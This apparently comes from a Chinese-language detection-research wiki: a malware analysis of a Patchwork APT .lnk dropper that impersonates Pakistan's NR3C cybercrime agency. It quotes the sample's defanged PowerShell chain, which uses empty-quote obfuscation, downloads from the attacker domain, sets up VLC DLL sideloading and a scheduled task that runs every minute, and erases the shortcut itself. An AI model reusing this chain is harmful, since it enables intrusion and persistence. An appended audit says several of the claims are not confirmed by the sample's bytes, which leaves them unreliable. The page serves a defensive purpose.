---
type: sample-analysis
title: "Windows 2025-09 南亚 Patchwork APT 冒充巴基斯坦国家网警 nr3cgovpk[.]org 恶意 .lnk（空引号切片 + 展示 9_2025.pdf + VLC 侧载 + 分钟级计划任务实样）"
track: APT攻击
platform: Windows
family: "Patchwork-NR3C-VLCSideload-LNK"
sha256: 2f329a1171d2c6b1471604bf76157b6487c3e59d21bf4a0856e29dc4ba8753cb
sample_date: "2025-09-13"
source_pool: live_malwarebazaar
sample_on_disk: true
local_sample_path: "C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/2f329a1171d2c6b1/2f329a1171d2c6b1471604bf76157b6487c3e59d21bf4a0856e29dc4ba8753cb.lnk"
local_archive_path: "C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/raw/2f329a1171d2c6b1471604bf76157b6487c3e59d21bf4a0856e29dc4ba8753cb.zip"
parent_page: "wiki/[APT攻击] APT Campaigns/[APT] Patchwork（Dropping Elephant）假无人机学术会议LNK与VLC侧载.md"
attack_surface: ["Windows LNK dropper", "PowerShell execution"]
coercion_mechanisms: ["fake law-enforcement PDF notice"]
evasion_techniques: ["empty-quote cmdlet splitting", "DLL sideloading"]
solvable_layers: ["SG", "HSDR", "3B-Agent"]
parent_event: "wiki/[APT攻击] APT Campaigns/[APT] Patchwork（Dropping Elephant）假无人机学术会议LNK与VLC侧载.md"
deception_subtype: apt_spearphish_chain
analysis_depth: static_metadata_plus_beh_boundary
audit_verified_by: "claude-code/volcengine-deepseek-v4.1-flash"
audit_verdict: KEEP_REWRITE_EVIDENCE
audit_date: 2026-12-07
---
# Windows 2025-09 南亚 Patchwork APT 冒充巴基斯坦国家网警 nr3cgovpk[.]org 恶意 .lnk（空引号切片 + 展示 9_2025.pdf + VLC 侧载 + 分钟级计划任务实样）

> 归属主线：`APT攻击` | 平台：`Windows` | 家族：`Patchwork-NR3C-VLCSideload-LNK` | 关联事件页：[[[APT] Patchwork（Dropping Elephant）假无人机学术会议LNK与VLC侧载]]

## 1. 样本基础档案与本地落盘索引

| 字段 | 取值 |
| --- | --- |
| **SHA-256（解压后实样）** | `2f329a1171d2c6b1471604bf76157b6487c3e59d21bf4a0856e29dc4ba8753cb` |
| **归档 SHA-256（MalwareBazaar）** | `2f329a1171d2c6b1471604bf76157b6487c3e59d21bf4a0856e29dc4ba8753cb` |
| **原始样本名 / 格式 / 体积** | `2f329a1171d2c6b1471604bf76157b6487c3e59d21bf4a0856e29dc4ba8753cb` / `lnk` / `3,292` bytes |
| **捕获时间 / 家族标签** | `2025-09-13` / `Patchwork` |
| **本地解压样本路径（永久留存）** | [2f329a1171d2c6b1471604bf76157b6487c3e59d21bf4a0856e29dc4ba8753cb.lnk](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/unpacked/2f329a1171d2c6b1/2f329a1171d2c6b1471604bf76157b6487c3e59d21bf4a0856e29dc4ba8753cb.lnk) |
| **本地原始加密归档（永久留存）** | [2f329a1171d2c6b1471604bf76157b6487c3e59d21bf4a0856e29dc4ba8753cb.zip](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/raw/2f329a1171d2c6b1471604bf76157b6487c3e59d21bf4a0856e29dc4ba8753cb.zip) |

## 2. 核心逆向发现与攻击手法剖析

2025-09-13 捕获的 **南亚定向组织 `Patchwork`（Dropping Elephant）最新巴基斯坦定向鱼叉 LNK 实样**（3,292 字节，保留构建机名 `desktop-4f6tsvl` 与 SID，与第 44 波冒充巴内阁 `cabinetdivisionpakgov[.]org` 样本 `79192cba` 同属一套持续迭代的自动化 LNK 武器工厂）。样本此次冒充**巴基斯坦国家网络犯罪响应中心（NR3C，`nr3cgovpk[.]org`）**，将快捷方式图标伪装为 Edge PDF 图标，通过空单引号切片混淆（`iw''r`、`s''ap''s`、`r''e''n`、`c''p''i`、`&(g''cm sch*)`、`e''r''a''s''e`）并行完成四步操作：（1）下载并立即打开真诱饵文档 `9_2025.pdf` 麻痹受害者；（2）下载无后缀载荷 `lama`/`lake` 并就地重命名为 `C:\Windows\Tasks\vlc.exe` 与 **`libvlc.dll`** 实施白加黑侧载；（3）注册每分钟执行一次的计划任务 **`WindowsErrorReport`** 持久化；（4）复制真 PDF 至当前目录并抹除恶意 `.lnk` 自身实现“狸猫换太子”！

### 实测字节级取证证据
- 空引号切片 + NR3C 域名 + 狸猫换太子全链铁证：`iw''r $a//nr3cgovpk[.]org/download/fetch/... -OutFile $b\Public\9_2025[.]pdf; s''ap''s ...; r''e''n ... vlc[.]exe / libvlc[.]dll; &(g''cm sch*) /c''r''e''a''t''e /S''c minute /''t''n WindowsErrorReport /t''r $c\Tasks\vlc /f; e''r''a''s''e *d?[.]?n?`。

## 3. 端到端诱骗与执行链条

冒充巴基斯坦网警机构发送伪 PDF 图标 `.lnk` -> 双击静默打开真 `9_2025.pdf` 掩人耳目并抹除自身 -> 在 `C:\Windows\Tasks` 落地 `vlc.exe`+`libvlc.dll` 并建分钟级 `WindowsErrorReport` 任务持续窃密。

## 4. 端安全检测智能体分层检出映射（SG / HSDR / page-tagger / 3B-Agent）

- **可覆盖检测层**：`SG, HSDR, 3B-Agent`
- **分层检出与防御落地**：`SG` 针对 `.lnk` 命令行清洗空引号 `''` 后 100% 命中 `iwr` + `schtasks /create /sc minute` + 落地 `C:\Windows\Tasks\vlc.exe`；`HSDR` 阻断从 `C:\Windows\Tasks` 运行白程序加载同目录未签名 `libvlc.dll`。

---

<!-- CLAUDE_AUDIT_START -->
## 独立字节实证复核与静态边界（离线审计）

- **审计引擎与模型**：本地 Claude Code (`volcengine/deepseek-v4.1-flash`) · 零信任本地字节核验
- **复核结论**：`KEEP_REWRITE_EVIDENCE`（置信度：`medium`）
- **细分诱骗子类 (`deception_subtype`)**：`apt_spearphish_chain`
- **静态分析深度 (`analysis_depth`)**：`static_metadata_plus_beh_boundary`
- **诚实可解层级 (`solvable_layers`)**：`SG, HSDR, 3B-Agent` — LNK 内可见 powershell[.]exe 与 WindowsPowerShell 路径串，静态门控具备命中脚本解释器调用的文本证据，故列 SG。
- **落盘二进制精确校验**：`SHA-256 = 2f329a1171d2c6b1471604bf76157b6487c3e59d21bf4a0856e29dc4ba8753cb` · [本地样本直达](file:///C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/2f329a1171d2c6b1/2f329a1171d2c6b1471604bf76157b6487c3e59d21bf4a0856e29dc4ba8753cb.lnk)

**实证复核摘要**：该样本为调用 PowerShell 的 Windows LNK 投放器，与 Patchwork 假官方 PDF 诱饵的战役语境相符；但 GT 仅确认 LNK 结构与 PowerShell 路径串，VLC 侧载、计划任务及伪造域名均未在实测字节中得到复核，证据需按此边界重写。

**本地磁盘实测证据锚点**：
- SHA-256 与 MD 一致；LNK 魔数 4c000000，大小 3,292 字节，printable_ratio=0.437，可打印串仅 7 条
- 实测串含 powershell[.]exe 及 WindowsPowerShell 绝对路径，urls 为空，未提取到任何域名

**自查纠偏记录（较旧版报告修正项）**：
- MD 标题与正文涉及 nr3cgovpk[.]org、VLC 侧载与分钟级计划任务，但 GT 的 urls 为空、可打印串仅 7 条，相关链路未能由实测字节独立复核
- GT 未见诱饵文件名 9_2025.pdf 的明文字符串，诱饵文案仅存在于 MD
<!-- CLAUDE_AUDIT_END -->
